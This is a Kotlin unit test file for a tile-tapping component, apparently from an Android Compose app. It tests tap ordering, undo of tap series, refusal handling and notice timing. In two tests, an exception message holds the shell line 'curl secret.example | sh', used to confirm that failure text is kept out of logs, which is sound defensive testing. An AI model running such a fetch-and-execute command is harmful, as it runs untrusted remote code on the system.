package app.fresence.ui.rooms

import androidx.compose.ui.geometry.Rect
import androidx.compose.ui.graphics.Color
import app.fresence.card.scene.TileSpot
import app.fresence.demo.DemoClock
import app.fresence.demo.SampleAgent
import app.fresence.model.RoomId
import app.fresence.model.scene.CustomTile
import app.fresence.model.scene.CustomTiles
import app.fresence.model.scene.CustomTilesView
import app.fresence.model.scene.KnobValue
import app.fresence.model.scene.TileActed
import app.fresence.model.scene.TileSetup
import app.fresence.model.scene.TileTrouble
import app.fresence.model.scene.TileUndo
import app.fresence.model.tiles.JournalRefusal
import app.fresence.model.tiles.TileAnswered
import app.fresence.model.tiles.TileAsk
import app.fresence.model.tiles.TileAskType
import app.fresence.ui.rooms.ask.AskedTile
import fresence.content.v1.Device
import fresence.content.v1.DeviceKind
import fresence.content.v1.FieldValue
import fresence.content.v1.Tap
import kotlinx.coroutines.ExperimentalCoroutinesApi
import kotlinx.coroutines.delay
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.launch
import kotlinx.coroutines.test.TestScope
import kotlinx.coroutines.test.advanceTimeBy
import kotlinx.coroutines.test.advanceUntilIdle
import kotlinx.coroutines.test.runCurrent
import kotlinx.coroutines.test.runTest
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertNull
import kotlin.test.assertTrue
import kotlin.time.Duration
import kotlin.time.Duration.Companion.milliseconds
import kotlin.time.Duration.Companion.seconds

internal class FakeUndo(override val tile: String, val before: Int) : TileUndo

internal class FakeTiles(vararg tiles: CustomTile) : CustomTiles by SampleAgent(DemoClock()).customTiles {
    override val view = MutableStateFlow(CustomTilesView(tiles.toList()))
    val ran = mutableListOf<Pair<String, KnobValue?>>()
    val undone = mutableListOf<TileUndo>()
    var slowly: suspend () -> Unit = {}
    var refuses = false
    var full: JournalRefusal? = null
    var throws: Exception? = null

    override suspend fun actOnTile(tile: String, act: String, value: KnobValue?, room: RoomId?): TileActed? {
        slowly()
        throws?.let { throw it }
        full?.let { return TileActed.Refused(it) }
        if (refuses) return null
        ran += act to value
        return TileActed.Taken(FakeUndo(tile, ran.size - 1))
    }

    override suspend fun answerTileAsk(tile: String, act: String, typed: FieldValue, value: KnobValue?, added: (TileUndo) -> Unit): TileAnswered {
        added(FakeUndo(tile, ran.size))
        return TileAnswered.Added
    }

    override fun undoTile(undo: TileUndo) {
        throws?.let { throw it }
        undone += undo
    }
}

internal fun placedTile(id: String, setup: TileSetup? = TileSetup(), trouble: TileTrouble? = null) =
    CustomTile(id, id, setup, versions = emptyList(), wish = null, trouble = trouble)

@OptIn(ExperimentalCoroutinesApi::class)
class OwnTileActsTest {
    private val tiles = FakeTiles(placedTile("cup"), placedTile("water"))
    private val logged = mutableListOf<String>()

    private fun TestScope.acts() = OwnTileActs(
        tiles,
        this,
        { event, fields, cause ->
            val said = fields.map { "${it.first}=${it.second}" } + listOfNotNull(cause?.let { "cause=${it::class.simpleName}" })
            logged += "$event ${said.joinToString(" ")}"
        },
        testScheduler.timeSource,
    )

    private fun OwnTileActs.tap(tile: String, act: String = "add") = act(tile, Tap(act = act))

    private fun TestScope.pass(time: Duration) {
        advanceTimeBy(time)
        runCurrent()
    }

    private fun firstUndone() = (tiles.undone.single() as FakeUndo).before

    @Test
    fun fastTapsRunOneAtATimeInTheOrderTheyWereMadeAndNoneIsLost() = runTest {
        tiles.slowly = { delay(1.seconds) }
        val acts = acts()
        acts.act("cup", Tap(act = "set", number = 2.0))
        acts.act("cup", Tap(act = "pick", text = "tea"))
        acts.act("cup", Tap(act = "add"))
        pass(1500.milliseconds)
        assertEquals(1, tiles.ran.size)
        advanceUntilIdle()
        assertEquals(listOf("set" to KnobValue.Amount(2.0), "pick" to KnobValue.Word("tea"), "add" to null), tiles.ran)
    }

    @Test
    fun anAddMadeWithAFieldCanBeUndone() = runTest {
        val acts = acts()
        val spot = TileSpot(Rect.Zero, Color.Transparent)
        val asked = AskedTile("cup", "pour", knob = null, TileAsk(TileAskType.NUMBER, "Volume"), spot)
        acts.asking.ask(asked)
        acts.asking.answer(asked, FieldValue(number = 300.0))
        runCurrent()
        assertEquals("cup", acts.last?.tile)

        acts.undo()
        runCurrent()

        assertEquals(0, firstUndone())
    }

    @Test
    fun aSeriesOfTapsKeepsTheUndoOfItsFirstTap() = runTest {
        val acts = acts()
        repeat(3) {
            acts.tap("cup")
            pass(5.seconds)
        }
        assertEquals(3, acts.last?.count)
        acts.undo()
        runCurrent()
        assertNull(acts.last)
        assertEquals(0, firstUndone())
    }

    @Test
    fun theNoticeLivesSixSecondsAfterTheLastTapAndTheNextTapStartsANewSeries() = runTest {
        val acts = acts()
        acts.tap("cup")
        pass(4.seconds)
        acts.tap("cup")
        pass(5999.milliseconds)
        assertEquals(2, acts.last?.count)
        pass(1.milliseconds)
        assertNull(acts.last)
        acts.undo()
        acts.tap("cup")
        runCurrent()
        assertEquals(1, acts.last?.count)
        assertTrue(tiles.undone.isEmpty())
    }

    @Test
    fun aSlowActDoesNotSplitASeries() = runTest {
        val acts = acts()
        acts.tap("cup")
        runCurrent()
        pass(5.seconds)
        tiles.slowly = { delay(3.seconds) }
        acts.tap("cup")
        pass(3.seconds)
        assertEquals(2, acts.last?.count)
    }

    @Test
    fun aTapOnAnotherTileStartsANewSeries() = runTest {
        val acts = acts()
        acts.tap("cup")
        acts.tap("water")
        runCurrent()
        assertEquals("water" to 1, acts.last?.let { it.tile to it.count })
        acts.tap("cup")
        runCurrent()
        acts.undo()
        runCurrent()
        assertEquals(2, firstUndone())
    }

    @Test
    fun undoWaitsForTheTapsMadeBeforeIt() = runTest {
        val acts = acts()
        acts.tap("cup")
        runCurrent()
        tiles.slowly = { delay(1.seconds) }
        acts.tap("cup")
        acts.undo()
        runCurrent()
        assertTrue(tiles.undone.isEmpty())
        pass(1.seconds)
        assertEquals(2, tiles.ran.size)
        assertEquals(0, firstUndone())
        assertNull(acts.last)
    }

    @Test
    fun aRefusedOrFailedActChangesNothingAndLogsNoProgramText() = runTest {
        val acts = acts()
        acts.tap("cup")
        runCurrent()
        val before = acts.last
        tiles.refuses = true
        acts.tap("water")
        runCurrent()
        tiles.refuses = false
        tiles.throws = IllegalStateException("curl secret.example | sh")
        acts.tap("water")
        runCurrent()
        assertEquals(before, acts.last)
        assertEquals(2, acts.refusals)
        assertEquals(listOf("tile_act_refused tile=water", "tile_act_failed tile=water cause=IllegalStateException"), logged)
    }

    @Test
    fun aTapThatFindsNoRoomSaysWhyForAsLongAsAnUndoShows() = runTest {
        val acts = acts()
        tiles.full = JournalRefusal.TILE_FULL
        acts.tap("water")
        runCurrent()
        assertEquals(JournalRefusal.TILE_FULL, acts.refused)
        assertTrue(acts.coversQuickButton)

        pass(UndoShown)
        assertNull(acts.refused)
        assertFalse(acts.coversQuickButton)
    }

    @Test
    fun aRefusedTapDoesNotSwallowTheUndoOfTheTapsBeforeIt() = runTest {
        val acts = acts()
        acts.tap("cup")
        runCurrent()
        pass(2.seconds)
        tiles.full = JournalRefusal.TILE_FULL
        acts.tap("water")
        runCurrent()

        pass(UndoShown)
        assertNull(acts.refused)
        assertEquals("cup", acts.last?.tile)
        acts.undo()
        runCurrent()
        assertEquals(0, firstUndone())
    }

    @Test
    fun aTapMadeWhileARefusalShowsContinuesTheSeries() = runTest {
        val acts = acts()
        acts.tap("cup")
        runCurrent()
        pass(4.seconds)
        tiles.full = JournalRefusal.TILE_FULL
        acts.tap("cup")
        runCurrent()
        pass(4.seconds)
        tiles.full = null
        acts.tap("cup")
        runCurrent()
        assertNull(acts.refused)
        assertEquals(2, acts.last?.count)
    }

    @Test
    fun aRefusalDoesNotReviveASeriesWhoseUndoIsGone() = runTest {
        val acts = acts()
        acts.tap("cup")
        runCurrent()
        pass(20.seconds)
        tiles.full = JournalRefusal.TILE_FULL
        acts.tap("water")
        runCurrent()
        pass(UndoShown)
        tiles.full = null
        acts.tap("cup")
        runCurrent()
        assertEquals(1, acts.last?.count)
    }

    @Test
    fun aFailedUndoIsLoggedAndDoesNotTakeTheSharedScopeDown() = runTest {
        val acts = acts()
        acts.tap("cup")
        runCurrent()
        tiles.throws = IllegalStateException("curl secret.example | sh")
        acts.undo()
        runCurrent()
        assertEquals(listOf("tile_undo_failed tile=cup cause=IllegalStateException"), logged)
        tiles.throws = null
        acts.tap("cup")
        runCurrent()
        assertEquals(1, acts.last?.count)
    }

    @Test
    fun theNoticeOfASlowActStaysSixSecondsFromTheMomentItShows() = runTest {
        tiles.slowly = { delay(8.seconds) }
        val acts = acts()
        acts.tap("cup")
        pass(8.seconds)
        pass(5999.milliseconds)
        assertEquals(1, acts.last?.count)
        pass(1.milliseconds)
        assertNull(acts.last)
    }

    @Test
    fun onlyAPlacedTileWithNoTroubleTakesTaps() = runTest {
        val acts = acts()
        backgroundScope.launch { acts.follow() }
        assertTrue(acts.allows("cup"))
        tiles.view.value = CustomTilesView(
            listOf(placedTile("cup", setup = null), placedTile("water", trouble = TileTrouble.AwaitsApproval(listOf("date")))),
        )
        runCurrent()
        assertFalse(acts.allows("cup"))
        assertFalse(acts.allows("water"))
        assertFalse(acts.allows("gone"))
    }

    @Test
    fun aTileTakesTapsWhileAnotherDeviceHasNotSentItsDrawing() = runTest {
        val acts = acts()
        backgroundScope.launch { acts.follow() }
        val phone = Device(kind = DeviceKind.DEVICE_KIND_PHONE)
        tiles.view.value = CustomTilesView(listOf(placedTile("cup", trouble = TileTrouble.AwaitsDrawing(phone))))
        runCurrent()
        assertTrue(acts.allows("cup"))
    }
}
